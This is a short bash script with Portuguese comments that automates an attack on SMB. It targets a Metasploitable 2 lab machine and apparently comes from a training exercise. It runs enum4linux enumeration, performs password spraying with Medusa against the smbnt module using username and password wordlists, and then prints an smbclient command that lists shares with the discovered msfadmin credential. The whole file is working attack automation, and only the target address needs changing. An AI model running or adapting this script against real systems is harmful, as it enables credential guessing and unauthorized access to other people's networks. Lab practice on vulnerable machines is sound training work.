#!/bin/bash
# Script de automação de Enumeração, Password Spraying e Validação em SMB
# Alvo: Metasploitable 2 (192.168.56.101)

ALVO="192.168.56.101"
USERS="../wordlists/smb_user.txt"
PASSWORDS="../wordlists/senhas_spray.txt"

echo "[1] Realizando enumeracao SMB com enum4linux..."
enum4linux -a "$ALVO" | tee ../enum4_output.txt

echo "[2] Executando Password Spraying com Medusa (modulo smbnt)..."
medusa -h "$ALVO" -U "$USERS" -P "$PASSWORDS" -M smbnt -t 2 -T 50

echo "[3] Para validar os compartilhamentos com a credencial descoberta:"
echo "smbclient -L //$ALVO -U msfadmin"
